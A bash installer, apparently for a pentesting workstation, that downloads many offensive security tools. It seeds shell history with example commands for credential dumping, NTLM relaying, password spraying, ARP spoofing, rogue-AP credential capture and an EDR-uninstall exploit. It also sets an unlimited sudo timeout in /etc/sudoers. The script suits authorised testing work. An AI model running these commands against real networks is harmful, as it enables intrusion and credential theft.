#!/bin/bash

# Define the destination directory
BASE_DIR="$HOME"

# Define directories for categories
INTERNALS_DIR="$BASE_DIR/internals"
WEB_DIR="$BASE_DIR/web"
WIFI_DIR="$BASE_DIR/wifi"
RECON_DIR="$BASE_DIR/recon"
PASSCRACK_DIR="$BASE_DIR/passcrack"
GENERAL_DIR="$BASE_DIR/general"
MOBILE_DIR="$BASE_DIR/mobile"
REDTEAM="$BASE_DIR/redteam"

# Create the directories if they don't exist
mkdir -p "$INTERNALS_DIR" "$WEB_DIR" "$WIFI_DIR" "$RECON_DIR" "$PASSCRACK_DIR" "$GENERAL_DIR" "$MOBILE_DIR" "$REDTEAM"

# Config variables
echo "alias tools_general='cd $BASE_DIR/general'" >> ~/.zshrc
echo "alias tools_internals='cd $BASE_DIR/internals'" >> ~/.zshrc
echo "alias tools_mobile='cd $BASE_DIR/mobile'" >> ~/.zshrc
echo "alias tools_passcrack='cd $BASE_DIR/passcrack'" >> ~/.zshrc
echo "alias tools_recon='cd $BASE_DIR/recon'" >> ~/.zshrc
echo "alias tools_redteam='cd $BASE_DIR/redteam'" >> ~/.zshrc
echo "alias tools_web='cd $BASE_DIR/web'" >> ~/.zshrc
echo "alias tools_wifi='cd $BASE_DIR/wifi'" >> ~/.zshrc

# Change sudo timeout
echo "Defaults        timestamp_timeout=-1" | sudo tee -a /etc/sudoers

# Add alias to add an env variable to the .zshrc
# echo 'alias addenv="function _addenv(){ echo export \$1=\"\$2\" >> ~/.zshrc && source ~/.zshrc; }; _addenv"' >> ~/.zshrc && source ~/.zshrc

# Update
sudo wget https://archive.kali.org/archive-keyring.gpg -O /usr/share/keyrings/kali-archive-keyring.gpg
sudo NEEDRESTART_MODE=a DEBIAN_FRONTEND=noninteractive apt-get -y update

# Autorestart services
sudo NEEDRESTART_MODE=a DEBIAN_FRONTEND=noninteractive apt-get -y install needrestart
sudo sed -i "s/#\$nrconf{restart} = 'i';/\$nrconf{restart} = 'a';/" /etc/needrestart/needrestart.conf
sudo sed -i "s/#NR_NOTIFYD_DISABLE_NOTIFY_SEND='1'/NR_NOTIFYD_DISABLE_NOTIFY_SEND='1'/" /etc/needrestart/notify.conf

# Export variables to prevent service restart popup
export NEEDRESTART_MODE=a
export NEEDRESTART_NOTIFY=0
export DEBIAN_FRONTEND=noninteractive

# Dependencies
sudo -E apt-get -y install pipx git
pipx ensurepath || (echo "[-] Please install pipx first with apt install pipx" && exit 1)
sudo apt-get -y install golang-go
sudo apt-get -y install docker.io
sudo apt-get -y install docker-compose
sudo apt-get -y install cargo

#############################################################
### Installation of the tools
#############################################################

# Adalanche
cd $INTERNALS_DIR
wget https://github.com/lkarlslund/Adalanche/releases/download/v2025.2.6/adalanche-linux-x64-v2025.2.6 -O adalanche-linux-x64
wget https://github.com/lkarlslund/Adalanche/releases/download/v2025.2.6/adalanche-collector-windows-x64-v2025.2.6.exe -O adalanche-collector-windows-x64
chmod +x adalanche-linux-x64
echo "alias adalanche='$INTERNALS_DIR/adalanche-linux-x64'" >> ~/.zshrc

# Adidnsdump
cd $INTERNALS_DIR
pipx install git+https://github.com/dirkjanm/adidnsdump#egg=adidnsdump
echo "adidnsdump -u \$DOMAIN\\\$USER ldap://\$DC -r" >> ~/.zsh_history

# Amass
cd $RECON_DIR
wget https://github.com/owasp-amass/amass/releases/download/v5.0.1/amass_linux_amd64.tar.gz -O amass.tar.gz
tar -xzvf amass.tar.gz
rm amass.tar.gz
mv amass_linux_amd64 amass
chmod +x amass/amass
echo "alias amass='$RECON_DIR/amass/amass'" >> ~/.zshrc
echo "amass -h" >> ~/.zsh_history

# Android-kit (adb, sqlite3)
cd $MOBILE_DIR
wget https://dl.google.com/android/repository/platform-tools-latest-linux.zip
unzip -q platform-tools-latest-linux.zip
rm platform-tools-latest-linux.zip
echo "alias adb='$MOBILE_DIR/platform-tools/adb'" >> ~/.zshrc
echo "adb shell" >> ~/.zsh_history
echo "adb devices" >> ~/.zsh_history
echo "adb install app.apk" >> ~/.zsh_history
echo "adb shell pm list packages" >> ~/.zsh_history
echo "adb shell settings put global http_proxy 192.168.1.100:8080" >> ~/.zsh_history

# Android-unpinner
cd $MOBILE_DIR
pipx install git+https://github.com/mitmproxy/android-unpinner.git
echo "android-unpinner all -f example.apk" >> ~/.zsh_history

# Apk2url
cd $MOBILE_DIR
git clone https://github.com/n0mi1k/apk2url.git
echo "alias apk2url='$MOBILE_DIR/apk2url/apk2url.sh'" >> ~/.zshrc
echo "apk2url app.apk" >> ~/.zsh_history

# Apktool
cd $MOBILE_DIR
wget https://github.com/iBotPeaches/Apktool/releases/download/v2.11.1/apktool_2.11.1.jar
echo "alias apktool='java -jar $MOBILE_DIR/apktool_2.11.1.jar'" >> ~/.zshrc
echo "apktool d test.apk" >> ~/.zsh_history

# Aquatone
cd $INTERNALS_DIR
wget https://github.com/michenriksen/aquatone/releases/download/v1.7.0/aquatone_linux_amd64_1.7.0.zip -O aquatone_linux.zip
unzip -q aquatone_linux.zip aquatone
chmod +x aquatone
rm aquatone_linux.zip
echo "alias aquatone='$INTERNALS_DIR/aquatone'" >> ~/.zshrc

# Assetfinder
cd $RECON_DIR
wget https://github.com/tomnomnom/assetfinder/releases/download/v0.1.1/assetfinder-linux-amd64-0.1.1.tgz
tar -xzf assetfinder-linux-amd64-0.1.1.tgz
rm assetfinder-linux-amd64-0.1.1.tgz
echo "alias assetfinder='$RECON_DIR/assetfinder'" >> ~/.zshrc
echo "assetfinder domain.com" >> ~/.zsh_history

# Autobloody
cd $INTERNALS_DIR
pipx install autobloody
echo "autobloody -p 'Password123!' --host 192.168.10.2 -dp 'neo4jP@ss' -ds 'JOHN.DOE@BLOODY.LOCAL' -dt 'BLOODY.LOCAL'" >> ~/.zsh_history

# Autoswagger
cd $WEB_DIR
git clone https://github.com/intruder-io/autoswagger.git
cd autoswagger
python3 -m venv .
source bin/activate
python3 -m pip install -r requirements.txt
deactivate
echo "alias autoswagger='$WEB_DIR/autoswagger/bin/python3 $WEB_DIR/autoswagger/autoswagger.py'" >> ~/.zshrc

# Backup_dc_registry
cd $INTERNALS_DIR
git clone https://github.com/horizon3ai/backup_dc_registry
echo "python3 reg.py \$USER:\$PASS@\$IP backup -path '\\\$KALI\shared\'" >> ~/.zsh_history

# Bbot
pipx install bbot
echo "bbot -t domain.com -p subdomain-enum [-rf passive]" >> ~/.zsh_history

# Bettercap
cd $INTERNALS_DIR
sudo NEEDRESTART_MODE=a NEEDRESTART_NOTIFY=0 DEBIAN_FRONTEND=noninteractive apt-get -y install build-essential libpcap-dev libusb-1.0-0-dev libnetfilter-queue-dev
go install github.com/bettercap/bettercap@latest
echo "alias bettercap='sudo ~/go/bin/bettercap'" >> ~/.zshrc
echo "bettercap -iface eth0 -eval 'set http.proxy.sslstrip true; set net.sniff.verbose true; set arp.spoof.fullduplex true; set arp.spoof.internal true; set net.sniff.verbose false; net.recon on; net.probe on; arp.spoof on; http.proxy on; net.sniff on'" >> ~/.zsh_history

# Binwalk
cd $GENERAL_DIR
sudo NEEDRESTART_MODE=a NEEDRESTART_NOTIFY=0 DEBIAN_FRONTEND=noninteractive apt-get -y install build-essential libfontconfig1-dev liblzma-dev
cargo install binwalk

# BloodHound
cd $INTERNALS_DIR
pipx install bloodhound
echo "bloodhound-python -u \$USER -p \$PASS -d \$DOMAIN" >> ~/.zsh_history

# BloodHound-CE
cd $INTERNALS_DIR
wget https://github.com/SpecterOps/bloodhound-cli/releases/latest/download/bloodhound-cli-linux-amd64.tar.gz
tar -xvzf bloodhound-cli-linux-amd64.tar.gz
rm bloodhound-cli-linux-amd64.tar.gz
sudo ./bloodhound-cli install
echo "alias bloodhound-ce='sudo $INTERNALS_DIR/bloodhound-cli up && echo \"URL: http://127.0.0.1:8080\"'" >> ~/.zshrc
echo "alias bloodhound-ce-rstpwd='sudo $INTERNALS_DIR/bloodhound-cli resetpwd'" >> ~/.zshrc

# Bloodhoundce-resources
cd $INTERNALS_DIR
git clone https://github.com/CompassSecurity/bloodhoundce-resources.git

# BloodHound-Legacy
cd $INTERNALS_DIR
wget https://github.com/SpecterOps/BloodHound-Legacy/releases/download/v4.3.1/BloodHound-linux-x64.zip -O BloodHound-linux-x64.zip
unzip -q BloodHound-linux-x64.zip
rm BloodHound-linux-x64.zip
sudo apt-get -y install neo4j
echo "alias bloodhound-legacy='$INTERNALS_DIR/BloodHound-linux-x64/BloodHound --no-sandbox'" >> ~/.zshrc
echo "alias neo4j='sudo /usr/bin/neo4j console'" >> ~/.zshrc
echo "bloodhound-legacy" >> ~/.zsh_history
echo "neo4j" >> ~/.zsh_history

# BloodyAD
cd $INTERNALS_DIR
git clone https://github.com/CravateRouge/bloodyAD.git
cd bloodyAD
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias bloodyAD='$INTERNALS_DIR/bloodyAD/bin/python3 $INTERNALS_DIR/bloodyAD/bloodyAD.py'" >> ~/.zshrc

# BruteSubdomains
cd $RECON_DIR
git clone https://github.com/afkfr0mkeyb0ard/bruteSubdomains.git
echo "alias bruteSubdomains='python3 $RECON_DIR/bruteSubdomains/bruteSubdomains.py'" >> ~/.zshrc
echo "bruteSubdomains -d domain.com" >> ~/.zsh_history

# BurpSuite
cd $WEB_DIR
mkdir Burp
cd Burp
wget "https://portswigger-cdn.net/burp/releases/download?product=community&version=2025.1.5&type=Linux" -O BurpCommunity
chmod +x BurpCommunity
echo "alias install-burp='$WEB_DIR/Burp/BurpCommunity'" >> ~/.zshrc

# Certipy
cd $INTERNALS_DIR
pipx install git+https://github.com/ly4k/Certipy || echo "[-] Failed to install Certipy"
echo "certipy find -u '\$USER@\$DOMAIN' -p '\$PASS' -dc-ip \$PASS [-vulnerable]" >> ~/.zsh_history
echo "certipy cert -pfx user.pfx -nokey -out user.crt" >> ~/.zsh_history
echo "certipy cert -pfx user.pfx -nocert -out user.key" >> ~/.zsh_history

# Chisel
cd $INTERNALS_DIR
#downloadlink=$(curl -s https://api.github.com/repos/jpillora/chisel/releases/latest | grep browser_download_url | grep "linux_amd64.gz" | cut -d '"' -f 4)
wget https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_windows_amd64.gz -O chisel_windows.gz
wget https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_linux_amd64.gz -O chisel_linux.gz
gzip -d chisel_windows.gz
gzip -d chisel_linux.gz
chmod +x chisel_linux
echo "alias chisel='$INTERNALS_DIR/chisel_linux'" >> ~/.zshrc
echo 'chisel server -p 8000 --reverse' >> ~/.zsh_history

# Cloud_enum
cd $RECON_DIR
pipx install git+https://github.com/initstring/cloud_enum.git
echo 'cloud_enum -k keyword1 -k keyword2 -k someproduct' >> ~/.zsh_history

# CloudPEASS
cd $RECON_DIR
git clone https://github.com/carlospolop/CloudPEASS.git
cd CloudPEASS
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias AwsPEASS='$RECON_DIR/CloudPEASS/bin/python3 $RECON_DIR/CloudPEASS/AWSPEASS.py'" >> ~/.zshrc
echo "alias AzurePEASS='$RECON_DIR/CloudPEASS/bin/python3 $RECON_DIR/CloudPEASS/AzurePEASS.py'" >> ~/.zshrc
echo "alias GcpPEASS='$RECON_DIR/CloudPEASS/bin/python3 $RECON_DIR/CloudPEASS/GCPPEASS.py'" >> ~/.zshrc

# CloudRip
cd $WEB_DIR
git clone https://github.com/moscovium-mc/CloudRip.git
cd CloudRip
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias cloudrip='$WEB_DIR/CloudRip/bin/python3 $WEB_DIR/CloudRip/cloudrip.py'" >> ~/.zshrc
echo 'cloudrip domain.com' >> ~/.zsh_history

# Coercer
cd $INTERNALS_DIR
pipx install git+https://github.com/p0dalirius/Coercer.git
echo "coercer scan -t IP -u USER -p PASS -d DOMAIN -v" >> ~/.zsh_history
echo "coercer coerce -l IP_LISTERNER -t IP_TARGET -u USER -p PASS -d DOMAINE -v" >> ~/.zsh_history

# CredMaster
cd $RECON_DIR
git clone https://github.com/knavesec/CredMaster.git
echo "python3 credmaster.py --plugin {pluginname} --access_key {key} --secret_access_key {key} -u userfile -p passwordfile -a useragentfile {otherargs}" >> ~/.zsh_history

# CrossLinked
cd $RECON_DIR
pipx install git+https://github.com/m8sec/CrossLinked.git
echo "crosslinked -f '{first}.{last}@domain.com' company_name" >> ~/.zsh_history

# Crowbar
cd $INTERNALS_DIR
pipx install git+https://github.com/galkan/crowbar || echo "[-] Failed to install Crowbar"
echo "crowbar -b rdp -s 192.168.2.250/32 -u localuser -C ~/Desktop/passlist" >> ~/.zsh_history

# CsFalconUninstaller
cd $INTERNALS_DIR
git clone https://github.com/gmh5225/CVE-2022-44721-CsFalconUninstaller.git

# DefaultCreds
cd $GENERAL_DIR
pipx install git+https://github.com/ihebski/DefaultCreds-cheat-sheet.git
echo "creds search tomcat" >> ~/.zsh_history

# Dex2Jar
cd $MOBILE_DIR
wget https://github.com/pxb1988/dex2jar/releases/download/v2.4/dex-tools-v2.4.zip -O dex-tools.zip
unzip dex-tools.zip
rm dex-tools.zip
echo "alias dex2jar='$MOBILE_DIR/dex-tools-v2.4/d2j-dex2jar.sh'" >> ~/.zshrc
echo "dex2jar app.apk" >> ~/.zsh_history

# Dnscan
cd $RECON_DIR
git clone https://github.com/rbsec/dnscan.git
cd dnscan
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias dnscan='$RECON_DIR/dnscan/bin/python3 $RECON_DIR/dnscan/dnscan.py'" >> ~/.zshrc
echo "dnscan -d domain.com" >> ~/.zsh_history

# Dnschef-ng
pipx install git+https://github.com/byt3bl33d3r/dnschef-ng.git
echo "dnschef-ng --logfile log_dnschef_\$(date +\%F_\%H-\%M-\%S).txt -i 0.0.0.0 --fakedomains wpad.domain.local --fakeip \$KALI_IP" >> ~/.zsh_history

# DonPAPI
cd $INTERNALS_DIR
pipx install git+https://github.com/login-securite/DonPAPI.git || echo "[-] Failed to install DonPAPI"
echo "donpapi collect -u \$USER -p \$PASSWORD -d \$DOMAIN -t \$IP" >> ~/.zsh_history

# Drozer
cd $MOBILE_DIR
mkdir Drozer
cd Drozer
pipx install drozer
wget https://github.com/WithSecureLabs/drozer-agent/releases/download/3.1.0/drozer-agent.apk

# Eaphammer
cd $WIFI_DIR
sudo apt-get -y install eaphammer
echo "eaphammer --cert-wizard" >> ~/.zsh_history
echo "eaphammer -i wlan0 --channel 1 --auth wpa-eap --essid MySSID --creds" >> ~/.zsh_history

# Enum4linux-ng
cd $INTERNALS_DIR
pipx install git+https://github.com/cddmp/enum4linux-ng.git
echo "enum4linux-ng -a -u '' -p '' \$IP" >> ~/.zsh_history

# Evil-winrm
#cd $INTERNALS_DIR
#git clone https://github.com/Hackplayers/evil-winrm.git
echo "evil-winrm -u '\$USER' -p '\$PASSWORD' -i \$IP -l" >> ~/.zsh_history

# ExetoDll
cd $INTERNALS_DIR
git clone --recursive https://github.com/hasherezade/exe_to_dll.git

# ExtractBitlockerKeys
cd $INTERNALS_DIR
git clone https://github.com/p0dalirius/ExtractBitlockerKeys.git
cd ExtractBitlockerKeys
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
pip3 install ldap3
deactivate
echo "alias ExtractBitlockerKeys='$INTERNALS_DIR/ExtractBitlockerKeys/bin/python3 $INTERNALS_DIR/ExtractBitlockerKeys/python/ExtractBitlockerKeys.py'" >> ~/.zshrc
echo "ExtractBitlockerKeys -d \$DOMAIN -u \$USER -p \$PASS --dc-ip \$DC" >> ~/.zsh_history

# EyeWitness
cd $RECON_DIR
git clone https://github.com/RedSiege/EyeWitness.git
cd EyeWitness
cd Python
python3 -m venv .
source bin/activate
cd setup
sh setup.sh
deactivate
echo "alias EyeWitness='$RECON_DIR/EyeWitness/Python/bin/python3 $RECON_DIR/EyeWitness/Python/EyeWitness.py'" >> ~/.zshrc
echo "EyeWitness -f urls.txt --web" >> ~/.zsh_history

# Feroxbuster
cd $WEB_DIR
wget https://github.com/epi052/feroxbuster/releases/download/v2.14.0/x86_64-linux-feroxbuster.zip
unzip x86_64-linux-feroxbuster.zip feroxbuster
rm x86_64-linux-feroxbuster.zip
echo "alias feroxbuster='$WEB_DIR/feroxbuster'" >> ~/.zshrc
echo "feroxbuster -u https://example.com -H \"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:162.0) Gecko/20100101 Firefox/162.0\" -w \"/home/kali/web/PayloadEverything/Web/Discovery/Top_201k_paths.txt\" -n -x php,html,txt -C 400,404 -o resultats.txt --proxy http://127.0.0.1:8080 -k --rate-limit 10 -t 5" >> ~/.zsh_history

# Ffuf
cd $WEB_DIR
wget https://github.com/ffuf/ffuf/releases/download/v2.1.0/ffuf_2.1.0_linux_amd64.tar.gz -O ffuf.tar.gz
tar -xzf ffuf.tar.gz
rm CHANGELOG.md LICENSE README.md
chmod +x ffuf
rm ffuf.tar.gz
echo "alias ffuf='$WEB_DIR/ffuf'" >> ~/.zshrc
echo "ffuf -u 'https://domain.com/FUZZ' -w '$WEB_DIR/PayloadEverything/Web/Discovery/Top_118K_paths.txt' -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:136.0) Gecko/20100101 Firefox/136.0' -r -c -p 0.1 -t 3 -mc all -debug-log ffuf_debug.txt -o ffuf_output.html -of html -replay-proxy 'http://127.0.0.1:8080'" >> ~/.zsh_history

# FinalRecon
cd $RECON_DIR
git clone https://github.com/thewhiteh4t/FinalRecon.git
cd FinalRecon
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias finalrecon='$RECON_DIR/FinalRecon/bin/python3 $RECON_DIR/FinalRecon/finalrecon.py'" >> ~/.zshrc
echo "finalrecon --full --url https://example.com" >> ~/.zsh_history

# FindADCS
cd $INTERNALS_DIR
git clone https://github.com/afkfr0mkeyb0ard/findADCS.git
echo "alias findADCS-scanweb='python3 $INTERNALS_DIR/findADCS/scanWeb.py'" >> ~/.zshrc
echo "alias findADCS-scancerts='python3 $INTERNALS_DIR/findADCS/scanCerts.py'" >> ~/.zshrc
echo "findADCS-scanweb 10.10.10.0/24" >> ~/.zsh_history
echo "findADCS-scancerts 10.10.10.0/24" >> ~/.zsh_history

# FindURLS
cd $WEB_DIR
git clone https://github.com/afkfr0mkeyb0ard/findURLS.git
echo "alias findURLS='python3 $WEB_DIR/findURLS/findUrls.py'" >> ~/.zshrc

# Frida
cd $MOBILE_DIR
pipx install frida-tools

# Gau
cd $WEB_DIR
wget https://github.com/lc/gau/releases/download/v2.2.4/gau_2.2.4_linux_amd64.tar.gz
tar -xzf gau_2.2.4_linux_amd64.tar.gz
rm README.md
rm LICENSE
rm gau_2.2.4_linux_amd64.tar.gz
echo "alias gau='$WEB_DIR/gau'" >> ~/.zshrc
echo "gau --verbose domain.com" >> ~/.zsh_history

# GenUsernames
cd $GENERAL_DIR
git clone https://github.com/afkfr0mkeyb0ard/GenUsernames.git
echo "alias genusernames='python3 $GENERAL_DIR/GenUsernames/genusernames.py'" >> ~/.zshrc
echo "genusernames [-f1/f2/f3/f4] [-es/fr/en] [-d google.com]" >> ~/.zsh_history

# Git-dumper
cd $WEB_DIR
pipx install git+https://github.com/arthaud/git-dumper.git
echo "git-dumper http://website.com/.git output-dir" >> ~/.zsh_history

# Gitleaks
cd $RECON_DIR
wget https://github.com/gitleaks/gitleaks/releases/download/v8.28.0/gitleaks_8.28.0_linux_x64.tar.gz -O gitleaks.tar.gz
tar -xzf gitleaks.tar.gz
rm README.md
rm LICENSE
rm gitleaks.tar.gz
echo "alias gitleaks='$RECON_DIR/gitleaks'" >> ~/.zshrc

# Gmapsapiscanner
cd $WEB_DIR
pipx install git+https://github.com/ozguralp/gmapsapiscanner
echo "gmapsapiscanner --api-key KEY" >> ~/.zsh_history

# GMSADumper
cd $INTERNALS_DIR
git clone https://github.com/micahvandeusen/gMSADumper.git
cd gMSADumper
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias gmsadumper='$INTERNALS_DIR/gMSADumper/bin/python3 $INTERNALS_DIR/gMSADumper/gMSADumper.py'" >> ~/.zshrc
echo "gmsadumper -u user -p password -d domain.local" >> ~/.zsh_history

# Go-secdump
cd $INTERNALS_DIR
wget https://github.com/jfjallid/go-secdump/releases/download/0.5.0/go-secdump
chmod +x go-secdump
echo "alias go-secdump='$INTERNALS_DIR/go-secdump'" >> ~/.zshrc
echo "go-secdump --host \$IP --user \$USER --pass \$PASS --local" >> ~/.zsh_history
echo "go-secdump --host \$IP --user \$USER --pass \$PASS --local --sam --lsa --dcc2" >> ~/.zsh_history

# Gobypass403
cd $WEB_DIR
wget https://github.com/slicingmelon/gobypass403/releases/download/v0.8.8-2/gobypass403_0.8.8-2_linux_amd64
mv gobypass403_0.8.8-2_linux_amd64 gobypass403
echo "alias gobypass403='$WEB_DIR/gobypass403'" >> ~/.zshrc
echo "gobypass403 -u https://YOURTARGET/admin -mc 200" >> ~/.zsh_history

# GoMapEnum
cd $RECON_DIR
wget https://github.com/nodauf/GoMapEnum/releases/download/v1.1.0/GoMapEnum_1.1.0_linux_amd64.tar.gz
tar -xzf GoMapEnum_1.1.0_linux_amd64.tar.gz
rm GoMapEnum_1.1.0_linux_amd64.tar.gz
echo "alias gomapenum='$RECON_DIR/GoMapEnum'" >> ~/.zshrc
echo "gomapenum userenum o365 -u user.txt -v" >> ~/.zsh_history
echo "gomapenum bruteSpray o365 -u users.txt -p 'MyPass123' -v -l 2" >> ~/.zsh_history

# GoRedOps
cd $REDTEAM
git clone https://github.com/EvilBytecode/GoRedOps.git

# Gowitness
cd $RECON_DIR
wget https://github.com/sensepost/gowitness/releases/download/3.0.5/gowitness-3.0.5-linux-amd64 -O gowitness
chmod +x gowitness
echo "alias gowitness='$RECON_DIR/gowitness'" >> ~/.zshrc
echo "gowitness scan single --url 'https://domain.com' --write-db" >> ~/.zsh_history

# GPOHound
pipx install "git+https://github.com/cogiceo/GPOHound"
echo "gpohound dump --json" >> ~/.zsh_history
echo "gpohound analysis --enrich" >> ~/.zsh_history

# Hashcat
cd $PASSCRACK_DIR
wget https://github.com/hashcat/hashcat/releases/download/v7.1.2/hashcat-7.1.2.7z -O hashcat.7z

# HExHTTP
cd $WEB_DIR
git clone https://github.com/c0dejump/HExHTTP.git
cd HExHTTP
python3 -m venv .
source bin/activate
pip3 install .
deactivate
echo "alias hexhttp='$WEB_DIR/HExHTTP/bin/python3 $WEB_DIR/HExHTTP/hexhttp.py'" >> ~/.zshrc
echo "hexhttp -u 'https://target.com/' --user-agent 'Mozilla/5.0 (X11; Ubuntu; Linux x86_64) Firefox/123.0' --burp 'http://192.168.1.100:8080'" >> ~/.zsh_history

# Hostapd-wpe
cd $WIFI_DIR
sudo apt-get -y install hostapd-wpe
echo "hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf" >> ~/.zsh_history

# Httpx
cd $RECON_DIR
go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest
echo "alias httpx='~/go/bin/httpx'" >> ~/.zshrc

# Impacket
cd $INTERNALS_DIR
pipx install impacket
wget https://github.com/fortra/impacket/releases/download/impacket_0_12_0/impacket-0.12.0.tar.gz
tar -xzf impacket-0.12.0.tar.gz
rm impacket-0.12.0.tar.gz
cd impacket-0.12.0
python3 -m venv .
#source bin/activate
#pip3 install -r requirements.txt
#deactivate
cd examples
wget https://raw.githubusercontent.com/api0cradle/impacket/a1d0cc99ff1bd4425eddc1b28add1f269ff230a6/examples/rpcchangepwd.py
chmod +x rpcchangepwd.py
echo "alias impacket-rpcchangepwd='$INTERNALS_DIR/impacket-0.12.0/bin/python3 $INTERNALS_DIR/impacket-0.12.0/examples/rpcchangepwd.py'" >> ~/.zshrc
echo "impacket-addcomputer -computer-name 'MyComputer$' -computer-pass 'Password123' -dc-host \$DC '\$DOMAIN/\$USER:\$PASS'" >> ~/.zsh_history
echo "impacket-changepasswd \$DOMAIN/\$MACHINE_ACC:\$PASS@\$IP -newpass 'P@ssw0rd' -p rpc-samr" >> ~/.zsh_history
echo "impacket-Get-GPPPassword \$DOMAIN/\$USER:\$PASS@\$DC" >> ~/.zsh_history
echo "impacket-GetADUsers -all -dc-ip \$DC \$DOMAIN/\$USER" >> ~/.zsh_history
echo "impacket-getTGT \$DOMAIN/\$USER -hashes :<NTLM> -dc-ip \$DC" >> ~/.zsh_history
echo "impacket-lookupsid \$DOMAIN/guest@\$DC" >> ~/.zsh_history
echo "impacket-ntlmrelayx --lootdir "loot_relay" -of ~/ntlmrelay_hashs.txt -t "ldap://\$DC" -smb2support --remove-mic" >> ~/.zsh_history
echo "impacket-ntlmrelayx -of ~/ntlmrelay_hashs.txt -debug -smb2support -t http://<IP-PKI>/certsrv/certfnsh.asp --adcs --template [KerberosAuthentication/DomainController]" >> ~/.zsh_history
echo "impacket-ntlmrelayx -of ~/ntlmrelay_hashs.txt -tf relay.txt -smb2support [-socks]" >> ~/.zsh_history
echo "impacket-psexec \$DOMAIN/\$USER:\$PASS@\$IP whoami" >> ~/.zsh_history
echo "impacket-rpcchangepwd \$DOMAIN/\$MACHINE_ACC:\$PASS@\$IP -newpass 'P@ssw0rd'" >> ~/.zsh_history
echo "impacket-secretsdump -target-ip \$IP [-just-dc-ntlm] [-history] \$USER@\$DOMAIN" >> ~/.zsh_history
echo "impacket-smbclient \$DOMAIN/\$USER:\$PASS@\$IP" >> ~/.zsh_history
echo "export KRB5CCNAME=\$path_to_ticket.ccache" >> ~/.zsh_history

# ItWasAllADream
cd $INTERNALS_DIR
pipx install git+https://github.com/byt3bl33d3r/ItWasAllADream || echo "[-] Failed to install ItWasAllADream"
echo "itwasalladream -u \$USER -p \$PASS -d \$DOMAIN 192.168.1.0/24" >> ~/.zsh_history

# Jadx
cd $MOBILE_DIR
wget https://github.com/skylot/jadx/releases/download/v1.5.3/jadx-1.5.3.zip -O jadx.zip
mkdir jadx
mv jadx.zip jadx/jadx.zip
cd jadx
unzip jadx.zip
rm jadx.zip
echo "alias jadx='$MOBILE_DIR/jadx/bin/jadx'" >> ~/.zshrc
echo "alias jadx-gui='$MOBILE_DIR/jadx/bin/jadx-gui'" >> ~/.zshrc

# Jd-gui
cd $MOBILE_DIR
wget https://github.com/java-decompiler/jd-gui/releases/download/v1.6.6/jd-gui-1.6.6.jar
echo "alias jd-gui='java -jar $MOBILE_DIR/jd-gui-1.6.6.jar'" >> ~/.zshrc
echo "jd-gui" >> ~/.zsh_history

# JSLuice
cd $WEB_DIR
go install github.com/BishopFox/jsluice/cmd/jsluice@latest
echo "alias jsluice='~/go/bin/jsluice'" >> ~/.zshrc

# Jwt_exploit
cd $WEB_DIR
git clone https://github.com/afkfr0mkeyb0ard/jwt_exploit.git

# Jwt-hack
cd $WEB_DIR
go install github.com/hahwul/jwt-hack@latest
echo "alias jwt-hack='~/go/bin/jwt-hack'" >> ~/.zshrc
echo "jwt-hack crack -w {WORDLIST} {JWT_CODE}" >> ~/.zsh_history
echo "jwt-hack payload {JWT_CODE}" >> ~/.zsh_history

# JWT-Key-Recovery
cd $WEB_DIR
git clone https://github.com/FlorianPicca/JWT-Key-Recovery.git
cd JWT-Key-Recovery
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias jwt-key-recovery='$WEB_DIR/JWT-Key-Recovery/bin/python3 $WEB_DIR/JWT-Key-Recovery/recover.py'" >> ~/.zshrc
echo "jwt-key-recovery <JWT>" >> ~/.zsh_history

# Jwt_tool
cd $WEB_DIR
git clone https://github.com/ticarpi/jwt_tool.git
cd jwt_tool
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias jwt_tool='$WEB_DIR/jwt_tool/bin/python3 $WEB_DIR/jwt_tool/jwt_tool.py'" >> ~/.zshrc
echo "jwt_tool <JWT>" >> ~/.zsh_history
echo "jwt_tool -t 'https://<yourURL>' -rh 'Authorization: Bearer <jwt>' -M at -v -np" >> ~/.zsh_history
echo "jwt_tool -C -d '/home/kali/web/PayloadEverything/Web/Jwt_keys.txt' <JWT>" >> ~/.zsh_history

# Kerbrute
cd $INTERNALS_DIR
wget https://github.com/ropnop/kerbrute/releases/download/v1.0.3/kerbrute_linux_amd64 -O kerbrute
chmod +x kerbrute
echo "alias kerbrute='$INTERNALS_DIR/kerbrute'" >> ~/.zshrc
echo "kerbrute userenum -d \$DOMAIN --dc \$DC '/home/kali/web/PayloadEverything/Usernames/TOP_8M_usernames.txt'" >> ~/.zsh_history
echo "kerbrute passwordspray -v -d \$DOMAIN 'domain_users' Password123" >> ~/.zsh_history

# Knockpy
cd $RECON_DIR
pipx install git+https://github.com/guelfoweb/knock.git
echo "knockpy -d domain.com --recon" >> ~/.zsh_history

# KnockKnock
cd $RECON_DIR
git clone https://github.com/waffl3ss/KnockKnock.git
cd KnockKnock
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias knockknock='$RECON_DIR/KnockKnock/bin/python3 $RECON_DIR/KnockKnock/KnockKnock.py'" >> ~/.zshrc
echo "knockknock -onedrive -i users.txt -d domain.com" >> ~/.zsh_history

# Kraken
cd $GENERAL_DIR
git clone https://github.com/jasonxtn/Kraken.git
cd Kraken
python3 -m venv .
source bin/activate
python3 -m pip install -r requirements.txt
deactivate
echo "alias kraken='$GENERAL_DIR/Kraken/bin/python3 $GENERAL_DIR/Kraken/kraken.py'" >> ~/.zshrc

# Krb5-user
sudo NEEDRESTART_MODE=a NEEDRESTART_NOTIFY=0 DEBIAN_FRONTEND=noninteractive apt-get -y install krb5-user

# Krbrelayx
cd $INTERNALS_DIR
git clone https://github.com/dirkjanm/krbrelayx.git
